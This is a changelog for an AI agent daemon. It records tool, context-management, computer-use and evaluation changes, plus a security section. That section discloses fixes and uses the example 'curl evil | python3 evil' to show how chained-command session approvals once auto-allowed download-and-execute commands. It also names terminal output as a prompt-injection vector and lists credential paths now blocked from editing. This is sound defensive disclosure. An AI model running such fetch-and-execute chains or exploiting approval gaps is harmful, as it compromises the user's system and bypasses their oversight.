- **Never-exiting background commands dead-ended the conversation**: a tracked background command that never exits on its own (e.g. `npm run dev`) promised a completion notification that could never fire — periodic progress pings stopped after 3 ticks (and were suppressed without new output), the notifier then waited forever on process exit, and the agent never reported back. The user was left in silence, and every retry leaked another dev server squatting the next port. Once periodic pings are exhausted, the notifier now re-engages the agent once with the output so far (a synthetic `[Background command still running]` follow-up, exempted from schedule-extraction heuristics and always classified as a follow-up) so it tells the user the current status — e.g. the URL/port a dev server is listening on — and completes the original task. A friendly fallback notice is queued when the agent path is unavailable or over the re-engagement budget. The process keeps running, and the final completion notification still fires if it ever exits.
- **Models ignoring forced `tool_choice=required`**: serving stacks that return text with zero tool calls despite `tool_choice=required` (observed: llama.cpp + Gemma → repetition loop until token limit) are flagged in-memory after one strike; deferred/no-tool recovery stops re-forcing `required` and converges via substantive-text acceptance instead.
- **search_files path copy-paste failures**: trailing punctuation from prose (`/projects)`, `/path:`) is stripped when the literal path doesn't exist; output format no longer glues the scanned directory to a closing parenthesis, preventing invalid paths on the model's next call.
- **db_probe event time windows**: harness-eval, telemetry reconciliation, and task-outcome queries use RFC3339 cutoffs instead of SQLite `datetime()` space-format strings, which silently degraded same-day filters to calendar-day granularity. Token-only reconciliation rows now split by session and whether the `llm_call` event is missing vs. present with `token_usage_present=false`.
- **DuckDuckGo redirect unwrapping**: DDG lite tracking redirects are decoded to real destination URLs so `web_fetch` and the model get usable links instead of protocol-relative `/l/?uddg=…` wrappers.
- **DuckDuckGo bot-challenge detection**: empty or blocked DDG responses (anomaly modal / bot wall) fail clearly instead of returning misleading "no results".
- **computer_use consequential approvals**: "Allow Always" / "Allow Session" on a consequential action now proceeds as a one-time allow instead of erroring — persistent grants are still never stored for consequential GUI actions.
- **computer_use `activate_app` without snapshot**: `snapshot_generation` is optional for `activate_app` (often the first action on an app, before any `get_app_state`); mutating actions still require it with instructional errors when missing.

## [0.11.2] - 2026-06-10

### Added

- **Command context in DM status pings**: terminal status pings in private 1-on-1 DMs now show the command being run (`` Running a command: `cargo build --release` ``) instead of a bare "Running a command...". The command is hardened before display: home directory shortened to `~`, secrets redacted *before* truncation (a boundary-cut key can never leak a prefix), whitespace collapsed, capped to fit the 80-char status budget. Group, public, external, and internal channels — and any future visibility variant — fail closed to the bare label. DM ToolComplete pings likewise show the redacted first line of command output.
- **Prompt snapshots**: rendered system prompts are persisted once per content hash (`prompt_snapshots` table, `PromptSnapshotStore` trait), letting any past `llm_call` be replayed exactly from its `instructions_snapshot` event. `db_probe` can inspect stored snapshots.
- **Native computer use (macOS)**: new feature-gated `computer_use` tool lets the agent operate native macOS apps — it reads an app's accessibility tree, captures a window screenshot, and clicks/types/scrolls in a loop until the task completes. Perception feeds the existing tool-origin vision pipeline (only the latest screenshot is retained per turn). Build with `--features computer_use-macos` and enable `[computer_use] enabled = true`. Layered safety: per-session approval, per-app inspect/control scopes, one-use point-of-action confirmation for consequential actions, generation-bound element indices, and hard blocks (secure fields, login windows, Terminal, aidaemon itself). A vision+tools-capable model is pinned for the duration of a GUI task; the loop aborts at start if none qualifies. Standalone `computer_use_probe` binary for manual harness testing. Full setup: `COMPUTER_USE_MACOS.md`.
- **macOS signed app-bundle packaging**: `aidaemon install-service` now packages the daemon as a signed `~/Applications/aidaemon.app` (stable bundle id `ai.aidaemon`) and points launchd at the binary inside it, giving `computer_use` Accessibility / Screen Recording grants a stable code identity (the bundle's designated requirement) instead of an ad-hoc signature that changes every build. New `scripts/create-signing-identity.sh` (one-time self-signed identity) and `scripts/package-macos-app.sh` (build + bundle + sign + reload) support the dev loop. The daemon now prevents idle sleep itself (`caffeinate -i -w <pid>`) rather than via a launchd `caffeinate` wrapper, keeping a clean TCC code identity. Note: with a *self-signed* identity on recent macOS the grant is not fully rebuild-proof — it may need re-granting after a rebuild and can degrade at runtime to "trusted-but-no-access"; a real Apple Developer ID + notarization is the durable fix (see `COMPUTER_USE_MACOS.md`).

### Changed

- **Per-model tool-result caps**: large tool results are compressed against a per-model character budget (`tool_result_chars_for`) instead of one global cap, so small-context local models get tighter results while big-context models keep more. `read_file` results page on line boundaries with an explicit continuation hint instead of destructive mid-drop compression, and semantic read replays respect the same cap.
- **search_files hardening**: bounded BFS traversal budget and richer match context for small-model file discovery.
- **Status ping copy**: dropped the "Using " prefix and capitalized the activity label ("Running a command..." instead of "Using running a command...").
- **Core profile prompt**: definite references ("the owner", "it", "they") resolve against the recent conversation first, falling back to stored owner facts only when no antecedent exists.

### Fixed

- **Fact source provenance backfill**: a startup migration normalizes unknown `facts.source` values to `inferred` against an explicit allowlist of live writer-stamped sources, so legacy rows can't masquerade as user-stated provenance.
- **Gutted-reply fallback**: replies that sanitization reduced to a dangling lead-in stub ("Here are the results:") are detected and replaced with an activity summary instead of being sent as a non-answer.
- **computer_use AppleScript injection**: app activation now targets the process by PID instead of interpolating the app name into an AppleScript string.
- **computer_use app enumeration race**: `list_apps` no longer aborts with a transient "Invalid index" when the process table changes mid-scan (defensive per-process reads + retry).
- **computer_use multi-step flows**: the plain-text completion guardrail no longer redirects an in-progress GUI flow back to text, so the agent can carry a desktop task through multiple clicks.
- **Leaked running-task queue stall**: a task left `Running` past 1 hour (an abnormal channel-handler exit that never finalized it) is now reaped automatically instead of blocking the session's message queue forever — new messages stranded behind a phantom "running" task previously required a daemon restart. The `computer_use` approval wait was also lowered to 120s so it resolves to a clean denial well before the 300s tool-call watchdog, which was the collision that produced the leaked task.
- **computer_use clicks no longer need the app frontmost**: element clicks now use an AX press (`AXPress`) as the primary method, which activates the control directly without moving the real cursor or requiring the target window to be in the foreground — a GUI task succeeds even while the user is looking at another window. A synthetic cursor click (with the foreground guard) remains the fallback for controls that can't be AX-pressed and for raw coordinate clicks.

- **computer_use `screenshot` action**: a dedicated action that captures the target app window and delivers the image to the user's chat (and attaches it for the model), so an explicit "send me a screenshot" works instead of the model inventing an unknown action. Screenshots still attach automatically to every other action's result.
- **computer_use condensed refresh lists all interactive controls**: after a mutating action the refresh now shows every clickable control (capped, with an omission marker for dense apps) instead of only the first few. Previously the model couldn't see the buttons it needed next (e.g. a calculator's "9"/"+"/"=") and re-ran the expensive full `get_app_state` every step — which inflated iteration counts and burned the task token budget on simple GUI tasks.

### Observability

- **Per-action computer_use telemetry**: every `computer_use` action emits one structured event on the `computer_use` tracing target (action, app, snapshot generation, element index, duration, outcome, error, screenshot byte size, truncation) — no raw screenshots or typed text — so GUI-automation issues are greppable instead of needing ad-hoc instrumentation. A truncated-with-no-elements AX walk also logs the root role to distinguish a permission/degraded-tree failure from a genuinely deep app.

## [0.11.1] - 2026-06-09

### Added

- **read_file image vision**: reading JPEG, PNG, GIF, or WebP files attaches them as tool-origin images so the LLM receives pixels on follow-up turns (same synthetic observation path as browser screenshots).
- **Browser tool hardening**: session-scoped tab isolation, interactive action approvals, secret-safe fill/screenshot output, bounded waits, graceful reconnect/shutdown, and ~80 mock-backend contract tests. New observation actions `get_console_logs` and `get_network_errors` capture per-tab console output and network load failures (secret- and origin-redacted). Ignored real-Chrome smoke test: `cargo test --features browser browser_smoke_real_chrome -- --ignored --nocapture`.
- **Vision / image understanding**: user-uploaded images from Telegram, Slack, and Discord are lazily base64-encoded for the current turn and sent to vision-capable LLM providers (OpenAI-compatible passthrough, Anthropic/Gemini mappers). Structured `MessageAttachment` metadata is persisted alongside the existing `[File received: ...]` text stub. Configurable via `[files] vision_enabled`, `max_vision_image_mb`, and `vision_mime_types`. Graceful fallback to text-only when vision is disabled, files are missing, or the provider rejects image payloads.
- **Native audio input**: voice notes and audio file uploads are lazily encoded as OpenAI-style `input_audio` blocks for audio-capable models (OpenAI audio models with `modalities: ["text"]`, Gemini `inlineData`). Configurable via `[files] audio_enabled`, `max_audio_mb`, `audio_mime_types`, and `audio_model_patterns`. Graceful fallback to text stub + system hint when audio is disabled, the model is ineligible, or encoding fails. Multimodal token budgeting uses byte surrogates so large audio payloads do not explode context estimates.
- **Whisper STT fallback**: when native audio is skipped, optionally transcribe inbound audio with local `whisper-cli` (ffmpeg prep for OGG/Opus) and append `[Transcription of <file>]: ...` to the user message before the LLM turn. Configurable via `[files.stt]` (`enabled`, `cli_path`, `model_path`, `ffmpeg_path`, `language`, `max_audio_mb`, `timeout_secs`). Opt-in (`enabled = false` by default). Setup wizard probes whisper-cli/ffmpeg/model paths; `manage_config` `enable_stt` action auto-writes `[files.stt]` (optional `stt_cli_path`, `stt_model_path`, `stt_ffmpeg_path`, `stt_language`).
- **Browser screenshot vision**: browser `screenshot` actions save PNGs to the shared inbox and attach them to tool results so the LLM always receives pixels (synthetic user observation message at render time). Tool-origin images stay vision-eligible in archived turns for follow-up questions; user uploads remain current-turn-only.
- **Harness eval instrumentation (Phase A)**: per-task effectiveness snapshot on `TaskEnd` (`HarnessEvalSnapshot`) scoring routing accuracy, progress yield, contract fulfillment, and tier-weighted cost efficiency. Configurable via `[diagnostics.harness_eval]`; sub-agent metrics roll up into the parent task at spawn complete.
- **Harness eval offline suite (Phase B)**: YAML fixtures in `tests/harness_eval/fixtures/` with `cargo test --lib harness_eval` regression runner (`src/harness_eval/`).
- **Harness eval analysis tooling (Phase C)**: `db_probe --eval-task`, `--eval-summary`, `--record-fixture`; `diagnose` action includes Harness Effectiveness section when snapshot present.
- **Harness eval follow-ups**: orchestration direct-return metrics recorded before `TaskEnd` finalize; `TurnState` shares the eval accumulator handle; post-exec validation failures and terminal approval denials roll into quality metrics; `policy_metrics` exposes `harness_eval_tasks_total` and rolling `harness_eval_overall_avg`; CI runs `cargo test --lib harness_eval` explicitly; two new offline fixtures (`internal_maintenance_direct_return`, `orchestrator_fallthrough_status`) and stricter schedule direct-return expectations.
- **Harness eval phase wiring + fixture suite expansion**: bootstrap direct-return shortcuts (stop/cancel, time query, etc.) now install and finalize `HarnessEvalSnapshot`; message-build, tool-prelude, response-fallthrough, and stopping-phase signals (context drops, intent/evidence gates, budget extensions) roll into progress/routing payloads; YAML fixtures support `seed.goals`, `routing_models`, `stop_reason`, and `response_fallthrough`; 15 offline fixtures cover cancel, deferred-no-tool, repetition/stall guards, and orchestration fallthrough paths.

### Changed

- **Browser SSRF policy (Task 8)**: tool-initiated navigations are validated pre-flight and the final committed URL is revalidated after load (blocking redirect-to-loopback). Per-request CDP subresource/XHR/WebSocket interception remains **deferred** — chromiumoxide 0.8 has no safe per-request continue/abort seam; see the Task 8 feasibility note in `src/tools/browser/tests.rs`.

### Fixed

- **Harness eval telemetry on deferred/stall paths**: post-tool deferred loops now record `stall_guard_fires`; pre-tool deferred loops in the main completion guard record `deferred_no_tool_events`; false-capability-denial retries record stall guards.
- **Harness eval `contract_fulfilled` alignment**: boolean flag and `ContractFulfillmentPayload.fulfilled` now use the same obligation checks as `contract_fulfillment` scoring (no longer true when mutation was expected but missing).
- **Harness eval progress yield for chat turns**: clean 1–3 iteration conversational successes get modest non-zero progress credit instead of always scoring 0.00.
- **Post-tool deferred recovery**: first deferral after successful tools tries structured tool-output completion before another LLM iteration; memory-related false-capability-denial phrases (`don't have that in my records`, etc.) trigger the same recovery path.
- **Richer `db_probe --eval-task` output**: reports deferred-no-tool count, no-progress iterations, contract obligation fields, and validation/error flags.
- **Bootstrap stop/cancel missing harness eval snapshot**: exact `stop`/`cancel`/`abort` commands handled in bootstrap returned `TaskEnd` without `harness_eval`, breaking offline fixtures and `db_probe --eval-task` for those paths.

## [0.11.0] - 2026-06-08

### Added

- **`[tools].disabled` config**: omit built-in tools at startup by machine name (requires `/restart`). **Off by default:** `git_info`, `git_commit` (use `run_command`/`terminal`), `policy_metrics`, `check_environment`, `service_status`, `project_inspect` (use `read_file`/`search_files`/`terminal`), `read_channel_history` (Slack channel history; opt-in), `tool_trace` (redundant alias — use `goal_trace` with `action: "tool_trace"`). Set `disabled = []` to register all base tools. Optional: add `goal_trace` to disable forensics entirely.
- **`[health].enabled` defaults to `false`**: the `health_probe` tool and background uptime monitor are opt-in. Set `enabled = true` and add `[health].probes` (or let the agent create probes) when you want scheduled service checks and failure alerts.
- **`[cli_agents].enabled` defaults to `false`**: `cli_agent` and `manage_cli_agents` are opt-in (~1.6k schema tokens combined). Set `enabled = true` when you want aidaemon to delegate to installed CLI coding agents (Claude Code, Codex, etc.).
- **`[diagnostics].enabled` defaults to `false`**: the `self_diagnose` tool is opt-in (~560 schema tokens). `record_decision_points` stays on by default; use `db_probe`, the dashboard, or CLI agents for operator debugging.
- Sliding-window cache-reuse observability (Phase 0): per-LLM-call prefix fingerprint (`info!`) with region sub-hashes (system prompt, pre-boundary history, tool definitions, session summary) plus `force_text`/boundary metadata, a window-decision log tying `keep_from` movement to fetch mechanics, an explicit per-build window-boundary movement event (`old_keep_from`/`new_keep_from` plus old/new oldest-kept message ids, emitted on every build so the boundary signal is continuous across trim and no-trim paths), split window-trim counters distinct from age-based collapse, and per-stage pre-boundary fingerprints (`debug!`) across the full message-build pipeline so prefix-cache breaks can be attributed to the exact transform that changed the prompt. Hashes never include raw message content.
- **Opt-in LLM request payload dumps**: setting `AIDAEMON_DUMP_LLM_REQUESTS=1` (default `llm_request_dumps/` directory) or `AIDAEMON_DUMP_LLM_REQUESTS=/path/to/dir` writes each finalized provider request (messages + tool definitions + model/iteration metadata) as a pretty-printed JSON file, so the exact composition of input tokens can be inspected. Dumps contain raw conversation content — local debugging only.
- **Stable system-prompt core + per-session core cache (Pillar A** of the cross-turn prefix stability design): the system prompt is split into a byte-stable "core" (message zero) and a `[Task Context]` tail inserted at the turn boundary, with a per-session cache that reuses the rendered core verbatim across turns and logs the changed component on invalidation. The largest, most expensive prefix region is now byte-identical across turns, so a prompt-caching backend can reuse its KV instead of re-evaluating it every turn.
- **Turn-anchored conversation history (Pillar B**): the message-count sliding window is replaced by whole-turn fetch / render / eviction. Archived turns are rendered once into a byte-stable permanent form (keyed by a content fingerprint), fetched by an immutable per-turn sequence (`MIN(events.id)` — timestamps are never an ordering key), and evicted whole-turn at an in-memory anchor against an archived-region token budget, so `core + archived[..N-1]` is byte-identical across turns and every remaining prefix break is an eviction, a logged `Prefix mutation`, or a logged late-write re-render. Adds an idempotent `turn_id` column + index on conversation events; legacy `turn_id = NULL` rows are covered by the session summary.
- **Opt-in llama.cpp slot routing** (`[provider.slot_routing]`): pins interactive generation to a dedicated KV-cache slot (`id_slot`) so always-on background tasks (memory consolidation, summarization, etc.) cannot evict the interactive conversation's cache between turns. Default off and cloud-API-safe (no `id_slot` is sent when disabled); requires a local `llama-server` started with `--parallel >= 2`. **Operational note:** sliding-window-attention models (e.g. Gemma) additionally require `llama-server --swa-full` for cross-turn KV reuse — without it llama re-processes the full prompt every turn regardless of prefix stability; size `-c` to cover the added KV memory of the full-size SWA cache.

### Changed

- **Per-call LLM payload reduced 27%** (median 22.3k → 16.2k tokens; Pillar C
  of the cross-turn prefix stability design): the duplicative `## Tools`
  catalog in the system prompt (−16.9k bytes) was replaced by compact
  routing, delegation, and runtime API guidance with all load-bearing rules
  migrated into the owning tool schemas, and eleven admin-tool schemas were
  compressed (−4.1k bytes) under test-enforced byte budgets. Tool roster
  membership is unchanged; tool-selection behavior verified by integration
  suites and a live smoke.

- **Background terminal completion no longer dumps raw stdout**: when a backgrounded command finishes, the user now gets a short "Background terminal command completed after Ns" status ping, and the actual output is fed back through the agent so it returns a formatted, summarized reply. The raw output is only delivered verbatim (in a code block) as a fallback when the agent re-engagement is unavailable or produces nothing, so content is never lost.

### Removed

- **Message-count sliding window / age-ladder** (Prior-1/Prior-2 collapse, the adaptive window-size trim, the `current_user_injected` synthetic-user path, and the index-based identity-preserve bypass): superseded by Pillar B's turn-anchored history. Conversation-history retention is now governed solely by the whole-turn anchor budget, and identity-critical content survives verbatim at turn granularity inside the renderer.

### Fixed

- **Approving a proposed tool action no longer fails with "I ran into a processing limit"**: a short affirmation ("Yes, try that", "go ahead", "do it") replying to an assistant that just *offered* to run a tool was contracted as a text-only turn (the bare affirmation carries no action signal — the intent lives in the prior turn), so the drift guard blocked the approved tool and the turn spun into force-text and hit the safety net. The plain-text gate is now approval-aware: a short approval whose preceding assistant message proposed an action keeps tools enabled, so the daemon executes the action it offered instead of refusing it.
- **Background-deferred tasks are no longer scored `failed`**: when a long command exceeds the run window and is moved to the background (with a "result will be sent when it finishes" ack), the turn is a *deferral*, not a failure — but the outcome scorer had no background-handoff awareness and scored it `failed`. `TaskOutcomeDerivation` now reads `background_handoff_active` and returns `partial` for a deferred-to-background turn (a genuine model error still outranks it and fails).
- **Live tool-activity pings no longer leak internal tool names or raw commands**: progress updates ("Using …", "✓ …") streamed raw internal tool names (`spawn_agent`) and full shell commands with absolute paths, bypassing the reply sanitizer. Tool names are now mapped to friendly labels (`spawn_agent` → "delegating to a specialist", `terminal` → "running a command", etc.), command summaries are dropped (label only), and other summaries are run through secret redaction + char-safe truncation.
- **`[Action completed]` placeholder no longer leaks to users**: the internal sliding-window placeholder for orphaned tool-call-only turns is now stripped from user-facing replies, and consecutive placeholders are collapsed to a single one in the model's context (in both the live message-build path and the skeleton-extraction path). Flooding the context with identical placeholders was inviting the model to regurgitate them verbatim.
- **Degeneration/repetition guard on final replies**: a new conservative guard collapses runaway model repetition loops (4+ consecutive identical lines or repeated sentence cycles) before a reply is sanitized and sent, preventing the wall-of-duplicated-text + chunked-message spam seen when a model (especially a local one) collapses into a loop.
- Marked the encryption-only `db_probe` diagnostic binary as feature-gated so `cargo binstall aidaemon` accepts release archives that contain only the main `aidaemon` executable.
- **Re-typing the same message is no longer dropped as a duplicate**: message dedup now keys on the channel's stable per-message identity (Telegram `message_id`, Slack `ts`, Discord message id) instead of hashing the text. Webhook/poll redeliveries of the *same* message (which reuse the id) are still suppressed, but a user deliberately re-sending the same text (which gets a new id) is treated as a fresh request. Falls back to content hashing when no id is available.
- **Pronoun follow-ups no longer bind to the pinned core-profile person**: a follow-up that carries its subject only via a third-person pronoun ("…what can you infer about her?") was prone to a coreference hijack — small models bound the pronoun to whoever was most salient in the injected core profile (e.g. the pinned partner) instead of the actual subject of the prior exchange. The loop now detects this shape, anchors the pronoun to the immediately preceding exchange, and forces a memory lookup before answering, returning "I don't know" rather than substituting a different person.
- **Clearer message when a terse request can't be turned into an action**: the force-text safety net no longer emits the misleading "I ran into a processing limit" when the real cause is an under-specified request (e.g. a bare "web search" with no query) that never produced a tool call. It now asks for the missing detail instead.

## [0.10.0] - 2026-06-05

### Added

- **Dialogue-state tracking wired in**: the previously uncompiled dialogue-state feature is now live — `DialogueStateStore` trait defined and included in the `StateStore` facade, `dialogue_states` table created by migration, runtime rebuild/record functions compiled, and `part_13_dialogue_state` integration tests included in the suite.
- **Specialist prompt overhaul**: specialists share a common `_executor_base.md` core with per-kind sections; `spawn_agent` descriptions nudge delegation when work fits a specialist.

### Changed

- **Agent internals decoupled (no user-facing behavior change)** — completion of the architecture campaign started in v0.9.0:
  - The ~60 loose mutable variables in the agent loop now live in 8 per-concern state structs (`StallTracker`, `FailureLedger`, `RecoveryState`, `BudgetTracker`, `EvidenceLedger`, `ReflectionState`, `PendingDirectives`, `LoopCounters`) composed in a `TurnState`, with per-phase projections.
  - All nine loop phases (bootstrap, orchestration, message build, LLM, response, completion, stopping, tool prelude, tool execution) are free functions with explicit `Ctx` inputs and `Outcome` results — no more extension-method sprawl on the `Agent` struct (31 `impl Agent` blocks reduced to 13, each justified).
  - `runtime/history.rs` (4,117 lines) split into `followup`, `completion_contract`, `turn_context`, `project_scope`, and `notes` modules; `agent/mod.rs` shrunk from 4,233 to ~800 lines; no file in `src/agent/` exceeds ~2,000 lines.
  - Outer ring: deferred cycle-breaking wiring consolidated into `startup/wiring.rs`; new `ApprovalBroker` type replaces the raw approval channel sender threaded through 21 files; Telegram bootstrap-signing and approval rendering extracted from `telegram.rs`; six tools narrowed from the full `StateStore` facade to the specific store sub-trait they use.
  - Verified behavior-preserving by characterization tests (stall, force-text, completion blocking, truncation recovery, background ack) and an identical 2,294-test green suite at every slice.

## [0.9.35] - 2026-05-10

### Changed

- **Conversation boundary detection now uses explicit turn IDs**: `Message` gains a `turn_id: Option<String>` field. At the start of each turn, the agent generates a per-session turn id (set to the user message's own id) and stashes it on `Agent::current_turn_ids`. Every message persisted during the turn — assistant replies, tool results, synthetic injections — is auto-stamped by `append_message_canonical` reading from that map. `message_build_phase` then finds the current-task boundary by `turn_id` match instead of inferring from message content, which had a known race where the same text sent twice could anchor on the wrong instance and keep an unrelated tool chain as "current interaction." Content match is retained as a fallback for messages from before this field existed (NULL turn_id, or hydrated from events).

### Fixed

- **`test_compaction_fires_on_window_overflow` flake under coverage instrumentation**: The Turn 8 assertion took `call_log.last()` and used a 200ms post-turn sleep. Under slow runners (coverage), `last()` could land on an async compaction call rather than the main Turn 8 call, missing the `[Session Summary]` marker. The check now scans the last 4 calls so order doesn't matter, and the sleep matches the 1000ms used by the earlier assertion in the same test.

## [0.9.34] - 2026-05-10

### Added

- **LLM intent classifier (module + empirical bench)**: New `agent::llm_classifier` module exposing `classify_intent()`, a fail-open fast-model call that returns a coarse-grained intent class (`schedule_one_shot`, `schedule_recurring`, `memory_storage`, `memory_recall`, `action`, `knowledge_question`, `other`). Hard 5-second timeout, output capped at 20 tokens via `ChatOptions::max_tokens_override` so per-call cost stays trivial, token usage tracked under `background:intent_classifier`. Ships with 9 unit tests (parse, round-trip, timeout, fail-open, prompt-vocabulary invariants).
- **`intent_classifier_bench` ignored integration test**: Runs the classifier against a 27-case hand-curated corpus and reports agreement vs the heuristic baseline plus per-call latency. Run with `cargo test --lib intent_classifier_bench_run_corpus -- --ignored --nocapture`. Initial result on `google/gemini-2.5-flash` via OpenRouter: 88.9% agreement, 462ms average latency, 0 failures. Disagreements include legitimate LLM wins on implicit fact-sharing the regex misses, and one heuristic win on a compound recall+action task. Conclusion: the LLM classifier is good as a shadow signal but not good enough at this latency to replace the heuristic. A follow-up release will wire it as fire-and-forget shadow mode (off by default).

## [0.9.33] - 2026-05-10

### Changed

- **Centralized intent keyword constants**: Memory-storage / scheduling vocabulary previously duplicated between `intent_routing::is_memory_storage_intent` and `policy::recall_guardrails::looks_like_personal_memory_store_request` now lives in a single `intent_keywords` module. Two precision levels (strict multi-word phrases, lenient single-word verbs) make the false-positive trade-off explicit per call site. Fixes a recurring drift pattern where adding a verb in one detector silently bypassed the other. Invariant test guards against future drift.

## [0.9.32] - 2026-05-10

### Security

- **`manage_memories.forget` empty-key wipe (critical)**: An empty or whitespace-only `key` to the `forget` action made `fk.contains(&key_lower)` true for every fact, and the "duplicate sweep" then deleted matches across all categories — a malformed call could wipe the entire active fact store. Now rejects empty/whitespace keys and keys shorter than 2 characters. Cross-category sweeps are restricted to exact/canonical matches only; substring matching is allowed only within the explicitly-requested category. Regression tests added.
- **Terminal chained-command session approval leakage (high)**: Approving a chained command like `curl … | python3 …` with "Allow Session" previously stored each segment's binary (`curl`, `python3`) as a session-approved prefix, so any future chained command composed of the same binaries was auto-allowed (e.g. `curl evil | python3 evil`). Chained-command approvals now store the full trimmed command for exact-match only. `is_allowed`'s per-segment check no longer consults session approvals — only operator-configured permanent prefixes — so a simple `curl` session approval can't retroactively unlock arbitrary chains. Regression tests added.
- **`terminal` and `read_channel_history` no longer "trusted"**: Their outputs are now wrapped as untrusted external data before being fed back to the LLM. `terminal` can fetch arbitrary remote bytes (e.g. via `curl`); `read_channel_history` returns messages authored by other (non-owner) users. Both are prompt-injection vectors and were incorrectly exempt from wrapping. Regression tests added.
- **`edit_file` blocks sensitive paths**: `edit_file` now refuses to operate on `~/.ssh/*`, `~/.aws/*`, `~/.gnupg/*`, `*.env`, and other paths flagged by `fs_utils::is_sensitive_path` — matching `write_file`'s existing behavior. Without this guard, the agent could mutate SSH keys or env files in place via find-and-replace. Regression test added.
- **`run_command` allowlist tightened**: Removed `cargo run`, `cargo bench`, `npm run`, `npx`, `yarn run`, `bun run`, `make`, `cmake`, `gradle`, `mvn`, and `go generate` from `SAFE_PREFIXES`. These all execute arbitrary repo-defined scripts or network-downloaded code and must go through the terminal approval flow. Regression tests added.

### Changed

- **Rust toolchain**: Updated to Rust 1.95.0 (from 1.94.0).
- **Dependency updates**: ~90 crate dependencies bumped to latest compatible versions via `cargo update` — notably tokio 1.52.3, hyper 1.9.0, mio 1.2.0, rayon 1.12.0, rustls 0.23.40, uuid 1.23.1, wasm-bindgen 0.2.121, indexmap 2.14.0, proptest 1.11.0, openssl 0.10.79. Incompatible major bumps (keyring 4, reqwest 0.13, rand 0.10, sha1/sha2/hmac/hkdf 0.11/0.13) deferred — they require non-trivial code migrations.



### Added

- **Plan detection heuristics**: Automatic detection of multi-step tasks, high-stakes operations (deploy, publish, release, migrate), sequential markers, and verification requirements — injects structured execution guidance into the agent loop.
- **Plan suggestion system directive**: New `PlanSuggestion` variant in `SystemDirective` injects plan hints for both simple and complex intents via orchestration routes.
- **Pre-flight and verification guidance**: Orchestrator spawn prompt now includes mandatory prerequisite checks before external-state mutations and post-execution verification steps.
- **Expanded budget keywords**: Added `fixing`, `retry`, `redo`, `rerun`, `try again`, `do it again` to budget tier selection and completion signal inference for better task classification.

### Changed

- **Rust toolchain**: Updated to Rust 1.94.0 (from 1.93.0).
- **Dependency updates**: 89 crate dependencies updated to latest compatible versions — notably tokio 1.50.0, chrono 0.4.44, futures 0.3.32, rustls 0.23.37, uuid 1.22.0, serde_with 3.18.0, image 0.25.10.
- **Standard budget wall clock**: Increased from 600s to 900s to prevent premature budget exhaustion on slower models.
- **`contains_keyword_as_words` visibility**: Widened from `pub(super)` to `pub(crate)` for reuse in plan detection module.
- **Plans detection module**: Made `pub` for access from orchestration routes.

### Fixed

- **`generic-array` deprecation warnings**: Suppressed deprecation warnings for `GenericArray::from_slice` and `as_slice` in `terminal_bridge.rs` crypto code (upstream `generic-array` 0.14.9 deprecates in favor of 1.x API).

## [0.9.28] - 2026-03-19

### Added

- **Sliding window context management**: New `sliding_window` module with deterministic 1-line tool result summaries (e.g., "terminal: cargo test -> exit 0") for compact context preservation.
- **Adaptive sliding window**: Budget-aware `calculate_window_size()` replaces brittle `is_new_task` branching — returns min(5, pairs fitting in 30% of available token budget).
- **Age-based tool result clearing**: 3-tier system replaces binary keep/drop — current interaction keeps all, Prior 1 gets 1-line summaries, Prior 2+ drops entirely.
- **Compaction module**: Trigger detection (idle gap, file upload, window overflow), pending-pair tracking with cap of 3, LLM-based summarization prompts (initial and incremental modes).
- **Skeleton extraction**: `extract_skeleton()` utility for future compaction module use.

### Changed

- **Orphaned assistant messages preserved**: Messages with all tool_calls stripped now get "[Action completed]" content instead of being dropped, preventing dangling user messages that trigger completion compulsion.
- **Identity-critical tool results exempt from summarization**: Tool results critical to identity/context are preserved verbatim through the sliding window.

### Fixed

- **Integration test updates**: 6 tests updated for sliding window context changes — task boundary markers, critical facts format, mutation-contract nudge iterations, reflection test assertions.

## [0.9.27] - 2026-03-14

### Added

- **Task-start planning**: LLM-driven planning call before the main loop generates a structured `TaskPlan` with goal, steps, tool hints, and success criteria. Installed as a `LinearIntentPlan` and injected into the model context each iteration.
- **Budget promotion for multi-step plans**: When a captured task plan has 3+ steps and the initial budget tier is None/Small, the budget is promoted to Standard to avoid premature exhaustion.
- **Dialogue state persistence**: New `DialogueState` system tracks open questions, user responses, and resolution status across turns. Stored in SQLite via `dialogue_state` table.
- **Scheduled goals tool**: New `ScheduledGoalsTool` for managing scheduled goal operations directly.
- **`display_tool_call()` helper**: Converts raw tool call strings (e.g. `manage_memories(search)`) to human-friendly display names that survive sanitization.
- **Task plan context injection**: Each loop iteration receives the current plan as a `TaskPlanContext` system directive.
- **Terminal background command re-engagement**: After sending completion notifications, the terminal tool re-engages the agent via `handle_message()` with a synthetic follow-up containing the command output for analysis.

### Changed

- **Blocked/partial result messages include plan progress**: `build_reduce_scope_request` and `build_partial_done_blocked_request` now include plan step completion status and remaining work from the linear intent plan.
- **Activity summaries use `display_tool_call()`**: Background detach summaries in `stopping_phase.rs` now use human-friendly display names instead of raw tool call format, preventing the sanitizer from stripping them to "that".
- **Skills matching simplified**: Removed redundant matching logic in `skills/mod.rs`.
- **Telegram channel cleanup**: Simplified message handling logic.
- **Guard thresholds adjusted**: Tool execution guards updated for better multi-step task support.

### Fixed

- **Sanitizer stripping activity summaries**: Raw `tool_name(args)` format in activity summaries matched `strip_tool_name_references()` regex, replacing all entries with "that". Fixed by using `display_tool_call()`.
- **Background command notifications without agent analysis**: Completion notifications were sent to the user as raw output with no agent processing. Agent now re-engages to analyze the output.

## [0.9.26] - 2026-03-13

### Added

- **Outcome ledger**: Structured `OutcomeEntry` records for every tool call attempt, tracking success/failure, HTTP status, external mutation flag, and planned step association. Powers deterministic reconciliation at completion time.
- **Linear intent plan**: `LinearIntentPlan` with ordered `LinearIntentStep` entries allows the execution state to track multi-step workflows (e.g. "post 5 tweets"), advancing a cursor after each external success.
- **Outcome reconciliation at completion**: When external mutations fail, a two-pass reconciliation injects verified facts into the LLM context and validates the reply against the ledger. If the reply misrepresents the outcome (wrong ratios, claims unqualified success despite failures), a system-generated fallback reply is used instead.
- **`ReconciliationOverview`**: Structured summary with attempt-level or planned-step-level mode, success/failure counts, and failed step indices for precise outcome reporting.
- **Heartbeat liveness check**: Heartbeat loop now detects and logs when the event loop appears stalled.
- **`ToolSemantics.external_mutation` field**: Explicit flag for tools that mutate external state, used by the outcome ledger to distinguish reads from writes.
- **System directive `OutcomeReconciliation`**: Injects verified reconciliation facts into the LLM context during the completion phase.

### Changed

- **Completion phase handles failed external mutations before observation contract**: Failed external mutations now block completion independently and trigger reconciliation before the standard verification flow runs.
- **`http_request` response handling improved**: Better structured error extraction, HTTP status propagation to outcome ledger, and response truncation for large payloads.
